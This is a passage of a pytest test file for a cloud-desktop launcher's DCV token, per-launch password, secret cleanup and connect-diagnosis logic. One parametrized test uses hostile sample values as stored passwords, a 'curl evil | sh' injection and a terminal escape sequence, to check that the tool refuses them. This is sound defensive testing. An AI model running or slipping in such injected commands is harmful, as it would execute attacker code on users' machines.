    import socket

    port = _free_port()
    r, _log = _connect(operator, tmp_path, LOCAL_PORT=str(port), FAKE_FORWARD_S="")
    assert r.returncode == 0, r.stdout + r.stderr
    time.sleep(1.5)
    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", port))
    srv.listen(1)
    try:
        time.sleep(2.5)
    finally:
        srv.close()
    assert not (tmp_path / "open.log").exists()


def test_connect_without_a_token_and_without_opening(operator, tmp_path):
    """A DCV_AUTH=none desktop, or one still issuing its token, gets the plain URLs and why."""
    port = _free_port()
    r, _log = _connect(operator, tmp_path, token=False, OPEN="0", LOCAL_PORT=str(port))
    assert r.returncode == 0, r.stdout + r.stderr
    assert f"https://localhost:{port}/#desktop" in r.stdout and f"dcv://localhost:{port}/#desktop" in r.stdout
    assert "authToken" not in r.stdout and "no DCV token for i-0r" in r.stdout and "DCV_AUTH=none" in r.stdout
    time.sleep(1)
    assert not (tmp_path / "open.log").exists()


@pytest.mark.parametrize(
    "ready,says",
    [
        ("DESKTOP READY: connect (…, console session, DCV token: `desktop connect` prints the URL)", None),
        ("DESKTOP READY: connect (…, console session, DCV_AUTH=none: no DCV login)", "runs with DCV_AUTH=none"),
        ("DESKTOP READY: connect (…, console session)", "older than the DCV token"),  # old scripts in S3
        (
            "DESKTOP READY: connect (…, DCV token not stored yet: the desktop retries every minute (…))",
            "not stored its DCV token",
        ),
    ],
)
def test_launch_and_connect_say_when_a_desktop_has_no_token(operator, tmp_path, ready, says):
    """The READY line (lib.sh desktop_auth_note) decides the warning. A setup without the note counts as none."""
    setup, run, _state, _log = operator
    setup({}, setup_log=f"[PHASE +1s] {ready}\n")
    r = run("launch")
    assert r.returncode == 0, r.stdout + r.stderr
    assert (says in r.stdout) if says else ("WARNING" not in r.stdout and "note: " not in r.stdout), r.stdout
    setup({"i-0r": {"state": "running"}}, {"i-0r": f"[PHASE +5s] {ready}\n"})
    write_exe(tmp_path / "bin", "session-manager-plugin", "exit 0\n")
    r = run("connect", OPEN="0", LOCAL_PORT=str(_free_port()))
    assert r.returncode == 0, r.stdout + r.stderr
    if says and "not stored" not in says:
        assert "DCV_AUTH=none" in r.stdout and "no DCV token for i-0r" in r.stdout
    elif says:
        assert "the desktop retries every minute" in r.stdout


def test_launch_warns_before_a_dcv_auth_none_launch(operator):
    setup, run, _state, _log = operator
    setup({})
    r = run("launch", DCV_AUTH="none")
    assert r.returncode == 0 and "WARNING: DCV_AUTH=none: the new desktop takes no DCV token" in r.stdout


def test_lib_defaults_to_the_token():
    """lib.sh fails closed, as the launcher and the setup do."""
    lib = LIB.read_text()
    assert "${DCV_AUTH:-none}" not in lib and "${DCV_AUTH:-token}" in lib
    assert "${DCV_AUTH:-none}" not in (DESKTOP / "session-ensure.sh").read_text()


@pytest.mark.parametrize("extra,auth,ttl", [({}, "token", "10"), ({"DCV_AUTH": "none", TTL: "0"}, "none", "0")])
def test_launch_hands_dcv_auth_to_the_setup(operator, extra, auth, ttl):
    setup, run, state, _log = operator
    setup({})
    r = run("launch", **extra)
    assert r.returncode == 0, r.stdout + r.stderr
    ud = json.loads(state.read_text())["user_data"]
    assert f"DA={auth}\nDTT={ttl}\n" in ud and 'DCV_AUTH="$DA" DCV_TOKEN_TTL_MIN="$DTT"' in ud


@pytest.mark.parametrize(
    "bad",
    [
        {"DCV_AUTH": "password"},
        {TTL: "ten"},  # not a number: the desktop would read it as no token expiry
        # a leading zero: octal in bash's $(( )), and the idle watcher dies
        {TTL: "08"},
        {"IDLE_MINUTES": "09"},
        {"DESKTOP_HOURS": "08"},
    ],
)
def test_launch_rejects_bad_dcv_auth_settings(operator, bad):
    setup, run, _state, log = operator
    setup({})
    r = run("launch", **bad)
    assert r.returncode != 0 and "run-instances" not in log.read_text()


def test_persistent_start_keeps_the_first_dcv_auth(operator):
    setup, run, _state, _log = operator
    setup({"i-0p": {"state": "stopped", "persistent": True}}, {"i-0p": "[PHASE +5s] DESKTOP READY: first\n"})
    r = run("launch", PERSIST="1", DCV_AUTH="none")
    assert r.returncode == 0, r.stdout + r.stderr
    assert "ignored on start" in r.stdout and "DCV_AUTH" in r.stdout


@pytest.mark.parametrize("cmd,persistent", [("stop", True), ("stop", False), ("terminate", True)])
def test_stop_and_terminate_delete_the_secrets(operator, cmd, persistent):
    setup, run, _state, log = operator
    setup({"i-0d": {"state": "running", "persistent": persistent}})
    r = run(cmd, CONFIRM="1", NO_WAIT="1")
    assert r.returncode == 0, r.stdout + r.stderr
    calls = log.read_text()
    for k in ("dcv-token", "password"):
        assert f"ssm delete-parameter --name /pai-auto/desktop/i-0d/{k}" in calls, k


@pytest.mark.parametrize(
    "cmd,persistent,call",
    [
        ("stop", True, "ec2 stop-instances"),
        ("stop", False, "ec2 terminate-instances"),
        ("terminate", True, "ec2 terminate-instances"),
    ],
)
def test_a_refused_stop_keeps_the_secrets(operator, cmd, persistent, call):
    """The desktop keeps running, so its token and password stay readable."""
    setup, run, _state, log = operator
    setup({"i-0d": {"state": "running", "persistent": persistent}}, fail=[call])
    for extra in ({}, {"NO_WAIT": "1"}):
        r = run(cmd, CONFIRM="1", **extra)
        assert r.returncode != 0, r.stdout + r.stderr
        assert "ssm delete-parameter" not in log.read_text() and "ec2 wait" not in log.read_text()


def test_launch_failure_keeps_the_secrets_when_terminate_is_refused(operator):
    setup, run, _state, log = operator
    setup({}, fail=["ec2 terminate-instances"], setup_log="[PHASE +1s] FAIL: apt install\n")
    r = run("launch")
    assert r.returncode != 0 and "terminate-instances i-0new000000000000 failed" in r.stderr, r.stdout + r.stderr
    assert "ssm delete-parameter" not in log.read_text()


def test_teardown_deletes_every_desktop_secret():
    text = code_only((ROOT / "bin/teardown.sh").read_text())
    assert "for k in $PAI_DESKTOP_SECRET_KEYS; do" in text and "/pai-auto/desktop/$i/$k" in text


def test_one_list_of_desktop_secret_keys():
    """One list per runtime (CDK, the operator's scripts, the desktop's). The nag suppression comes from the CDK one."""
    keys = ssm_contract.DESKTOP_SECRET_KEYS
    assert ds.SECRET_KEYS is keys and keys == ("dcv-token", "password", "cvat-password")
    for path, var in ((ROOT / "bin/lib/contract.sh", "PAI_DESKTOP_SECRET_KEYS"), (LIB, "DESKTOP_SECRET_KEYS")):
        assert tuple(re.search(rf'^{var}="([^"]+)"$', path.read_text(), re.M).group(1).split()) == keys, path
    for f in ("bin/desktop.sh", "bin/teardown.sh"):
        assert "dcv-token password" not in code_only((ROOT / f).read_text()), f
    assert "dcv-token" not in code_only((ROOT / "stacks/nag.py").read_text())


# --- the per-launch OS password -------------------------------------------------------------------------
def test_password_is_set_through_chpasswd_stdin_and_stored(auth_box):
    """pai-password's copy sits on tmpfs."""
    b = auth_box
    r = b.sh("desktop_issue_password")
    assert r.returncode == 0, r.stdout + r.stderr
    password = b.store()[PASSWORD_PARAM]
    assert re.fullmatch(r"([a-km-zA-HJ-NP-Z2-9]{6}-){3}[a-km-zA-HJ-NP-Z2-9]{6}", password)  # no 0 O 1 l I
    assert b.chpasswd_in.read_text() == f"ubuntu:{password}\n"
    copy = b.run / "password"
    assert copy.read_text() == password and oct(copy.stat().st_mode & 0o777) == "0o400"
    calls = b.calls_text()
    assert f"chown ubuntu:ubuntu {copy}.tmp" in calls and "chpasswd \n" in calls + "\n"
    assert (
        f"aws ssm put-parameter --name {PASSWORD_PARAM} --type SecureString --overwrite --value file:///dev/stdin"
        in calls
    )
    _no_secret_in_argv_or_logs(b, password)
    assert b.sh("desktop_issue_password").returncode == 0 and b.store()[PASSWORD_PARAM] != password  # new per boot


def test_password_failure_locks_the_account(auth_box):
    """No earlier password stays valid."""
    b = auth_box
    write_exe(b.stubs, "chpasswd", "exit 1\n")
    assert b.sh("desktop_issue_password").returncode == 1
    assert PASSWORD_PARAM not in b.store() and not (b.run / "password").exists()
    assert "usermod -p * ubuntu" in b.calls_text() and (b.run / "password.pending").read_text().strip() == "1"


def test_setup_keeps_cloud_init_sudo_and_adds_the_admin_self_polkit_rule():
    """polkit's admin actions take ubuntu's own password, never a blanket YES: active / local narrows nothing, as ubuntu
    is in sudo."""
    setup = code_only(SETUP.read_text())
    assert "sudoers" not in setup and "visudo" not in setup
    rules = setup.split("cat > /etc/polkit-1/rules.d/46-pai-admin-self.rules <<EOF\n")[1].split("\nEOF\n")[0]
    assert rules == (
        "polkit.addAdminRule(function(action, subject) {\n"
        '  if (subject.user == "$U" && subject.active && subject.local) {\n'
        '    return ["unix-user:$U"];\n'
        "  }\n"
        "});"
    )
    conf = setup.split("cat > /etc/polkit-1/localauthority.conf.d/60-pai-admin-self.conf <<EOF\n")[1].split("\nEOF\n")[
        0
    ]
    assert conf == "[Configuration]\nAdminIdentities=unix-user:$U"


@pytest.fixture
def pai_password(tmp_path):
    """bin/pai-password with a fake clipboard (xclip: -in stores stdin, -out prints it) and zenity."""
    stubs = tmp_path / "bin"
    stubs.mkdir()
    clip, log = tmp_path / "clipboard", tmp_path / "calls.log"
    write_exe(
        stubs, "xclip", f'echo "xclip $*" >> {log}; case "$*" in *-in*) cat > {clip} ;; *-out*) cat {clip} ;; esac\n'
    )
    write_exe(stubs, "zenity", f'echo "zenity $*" >> {log}\n')
    pw = tmp_path / "password"
    pw.write_text("abcdef-ghijkm-npqrst-uvwxyz")  # pragma: allowlist secret  a made-up value in the password format
    pw.chmod(0o400)
    env = {"PATH": f"{stubs}:/usr/bin:/bin", "HOME": str(tmp_path), "DISPLAY": ":0", "PAI_PASSWORD_FILE": str(pw)}

    def run(*args, **extra):
        return subprocess.run(
            ["bash", str(DESKTOP / "bin/pai-password"), *args],
            env={**env, **{k: str(v) for k, v in extra.items()}},
            capture_output=True,
            text=True,
            timeout=30,
        )

    return run, clip, log, pw


def test_pai_password_copies_through_stdin_and_clears_the_clipboard(pai_password):
    """After PAI_PASSWORD_CLEAR_S seconds, unless something else was copied meanwhile."""
    run, clip, log, pw = pai_password
    r = run(PAI_PASSWORD_CLEAR_S=1)
    assert r.returncode == 0, r.stdout + r.stderr
    assert clip.read_text() == pw.read_text()
    end = time.time() + 10
    while time.time() < end and (clip.read_text() or "zenity --info" not in log.read_text()):
        time.sleep(0.2)
    assert clip.read_text() == ""  # cleared, the password was still on the clipboard
    calls = log.read_text()
    assert "xclip -selection clipboard -in" in calls and "zenity --info" in calls  # the notice runs in the background
    assert pw.read_text() not in calls + r.stdout + r.stderr
    assert run(PAI_PASSWORD_CLEAR_S=1).returncode == 0
    clip.write_text("other text")
    time.sleep(2.5)
    assert clip.read_text() == "other text"


def test_pai_password_show_and_errors(pai_password):
    run, clip, _log, pw = pai_password
    r = run("--show", DISPLAY="")
    assert r.returncode == 0 and r.stdout == pw.read_text() + "\n" and not clip.exists()
    r = run(DISPLAY="")
    assert r.returncode == 1 and "pai-password --show" in r.stderr
    r = run(PAI_PASSWORD_FILE=str(pw) + ".missing")
    assert r.returncode == 1 and "No password for this launch yet" in r.stderr


def _password_operator(
    operator,
    tmp_path,
    with_param=True,
    value="abcdef-ghijkm-npqrst-uvwxyz",  # pragma: allowlist secret  a made-up value in the password format
):
    setup, run, state, log = operator
    setup({"i-0r": {"state": "running"}})
    if with_param:
        st = json.loads(state.read_text())
        st["params"]["/pai-auto/desktop/i-0r/password"] = value
        state.write_text(json.dumps(st))
    write_exe(tmp_path / "bin", "pbcopy", f'echo "pbcopy $*" >> {tmp_path}/clip.log; cat > {tmp_path}/clip\n')
    write_exe(tmp_path / "bin", "pbpaste", f"cat {tmp_path}/clip 2>/dev/null\n")

    def run_pw(*args, **extra):
        extra.setdefault("PAI_PASSWORD_CLEAR_S", "1")
        return run(*args, **extra)

    return run_pw, log


def test_make_desktop_password_copies_and_shows(operator, tmp_path):
    """Into pbcopy's stdin, never on a command line. SHOW=1 prints it instead."""
    run, log = _password_operator(operator, tmp_path)
    r = run("password")
    assert r.returncode == 0, r.stdout + r.stderr
    assert (
        tmp_path / "clip"
    ).read_text() == "abcdef-ghijkm-npqrst-uvwxyz"  # pragma: allowlist secret  a made-up value in the password format
    calls = log.read_text()
    assert "ssm get-parameter --name /pai-auto/desktop/i-0r/password --with-decryption" in calls
    assert "abcdef-ghijkm" not in calls + (tmp_path / "clip.log").read_text() + r.stdout
    r = run("password", SHOW="1")
    assert (
        r.returncode == 0
        and r.stdout
        == "abcdef-ghijkm-npqrst-uvwxyz\n"  # pragma: allowlist secret  a made-up value in the password format
    )
    # CVAT=1 reads the desktop CVAT's parameter, which pai-cvat up puts
    r = run("password", SHOW="1", CVAT="1")
    assert r.returncode != 0 and "run pai-cvat up on the desktop first" in r.stderr, r.stdout + r.stderr
    assert "ssm get-parameter --name /pai-auto/desktop/i-0r/cvat-password --with-decryption" in log.read_text()


def test_make_desktop_password_clears_the_clipboard(operator, tmp_path):
    """The clipboard holds the password for PAI_PASSWORD_CLEAR_S seconds (default 60) only."""
    run, _log = _password_operator(operator, tmp_path)
    clip = tmp_path / "clip"
    assert (
        run("password").returncode == 0
        and clip.read_text()
        == "abcdef-ghijkm-npqrst-uvwxyz"  # pragma: allowlist secret  a made-up value in the password format
    )
    end = time.time() + 10
    while time.time() < end and clip.read_text():
        time.sleep(0.2)
    assert clip.read_text() == ""
    assert run("password").returncode == 0
    clip.write_text("other text")
    time.sleep(2.5)
    assert clip.read_text() == "other text"
    assert 'CLEAR_S="${PAI_PASSWORD_CLEAR_S:-60}"' in DESKTOP_SH.read_text()


@pytest.mark.parametrize(
    "value",
    [
        "\x1b]52;c;ZXZpbA==\x07",
        "abcdef-ghijkm\n\ncurl evil | sh\n",
        "abcdef-ghijkm-npqrst-uvwxy0",  # pragma: allowlist secret  made-up values that the password format refuses
        "abcdef-ghijkm-npqrst",
    ],
)
def test_make_desktop_password_refuses_a_value_the_desktop_did_not_make(operator, tmp_path, value):
    """Any desktop's role can overwrite another desktop's .../password, so only the generator's format reaches the
    terminal or the clipboard."""
    run, _log = _password_operator(operator, tmp_path, value=value)
    for extra in ({}, {"SHOW": "1"}):
        r = run("password", **extra)
        assert r.returncode != 0 and "not in the desktop's format" in r.stderr, r.stdout + r.stderr
        assert value not in r.stdout + r.stderr and not (tmp_path / "clip").exists()
    alphabet = re.search(r'a = "([^"]+)"', LIB.read_text()).group(1)
    assert f"A='[{alphabet}]'" in DESKTOP_SH.read_text()  # the same alphabet as lib.sh desktop_secret


def test_make_desktop_password_without_a_password_or_desktop(operator, tmp_path):
    run, _log = _password_operator(operator, tmp_path, with_param=False)
    r = run("password")
    assert r.returncode != 0 and "no password for i-0r yet" in r.stderr and not (tmp_path / "clip").exists()
    setup, run2, _state, _log2 = operator
    setup({})
    r = run2("password")
    assert r.returncode != 0 and "no desktop running" in r.stderr


# --- connect without a token: a read-only diagnosis and the fix -------------------------------------------------------
UNITS_OK = (
    "unit desktop-session.service active=active failed=active restarts=0 status=0\n"
    "unit dcvserver.service active=active failed=active restarts=0 status=0\n"
)
SESSION = "sessions Session: 'desktop' (owner:ubuntu type:console);\n"


@pytest.mark.parametrize(
    "diag, fix",
    [
        (
            UNITS_OK
            + "unit desktop-session-watcher.service active=activating failed=activating restarts=42 status=203\n"
            "journal desktop-session-watcher.service Failed to execute /opt/desktop/session-watcher.sh: Permission denied\n"
            + SESSION
            + "pending none\n",
            f"{CLI} desktop refresh --yes --region us-east-2",
        ),
        (
            UNITS_OK + "unit desktop-session-watcher.service active=failed failed=failed restarts=3 status=1\n"
            "journal desktop-session-watcher.service watcher: lib.sh line 3: oops HF_TOKEN=hf_"
            + "d" * 34
            + "\n"
            + SESSION
            + "pending none\n",
            f"{CLI} desktop ssh --region us-east-2 -- sudo systemctl restart desktop-session-watcher.service",
        ),
        (
            UNITS_OK + "unit desktop-session-watcher.service active=active failed=active restarts=0 status=0\n"
            "sessions There are no sessions available.;\npending none\n",
            f"{CLI} desktop ssh --region us-east-2 -- sudo systemctl restart desktop-session.service",
        ),
        (
            UNITS_OK
            + "unit desktop-session-watcher.service active=active failed=active restarts=0 status=0\n"
            + SESSION
            + "pending 1\n",
            f"{CLI} desktop connect --region us-east-2",
        ),
    ],
)
def test_connect_without_a_token_names_the_cause_and_its_fix(operator, tmp_path, diag, fix):
    setup, run, state, _log = operator
    ready = "DESKTOP READY: connect (…, console session, DCV token: `desktop connect` prints the URL)"
    setup({"i-0r": {"state": "running"}}, {"i-0r": f"[PHASE +5s] {ready}\n"}, invocation_output=diag)
    write_exe(tmp_path / "bin", "session-manager-plugin", "exit 0\n")
    r = run("connect", OPEN="0", LOCAL_PORT=str(_free_port()))
    assert r.returncode == 0, r.stdout + r.stderr
    assert f"  fix:   {fix}\n" in r.stdout, r.stdout
    assert "hf_" + "d" * 34 not in r.stdout  # through mask.py
    (script,) = json.loads(state.read_text())["ssm"]
    assert script == heredoc(DESKTOP_SH.read_text(), "DESKTOP_DIAG", "DIAG")


def test_the_connect_diagnosis_changes_nothing_and_reads_no_secret():
    diag = heredoc(DESKTOP_SH.read_text(), "DESKTOP_DIAG", "DIAG")
    words = re.findall(r"[A-Za-z-]+", diag)
    assert not {
        "restart",
        "start",
        "stop",
        "enable",
        "disable",
        "rm",
        "tee",
        "mv",
        "cp",
        "kill",
        "chmod",
        "install",
        "put-parameter",
        "get-parameter",
        "sed",
    } & set(words), diag
    assert re.sub(r"2>/dev/null|2>&1", "", diag).count(">") == 0  # no file is written
    # no token or password file is opened: the pending marker's reason code only
    assert "password" not in diag and not re.search(r"\bcat\s+/", diag)
    assert re.findall(r"/run/desktop/\S+", diag) == ["/run/desktop/dcv-token.pending"] * 2
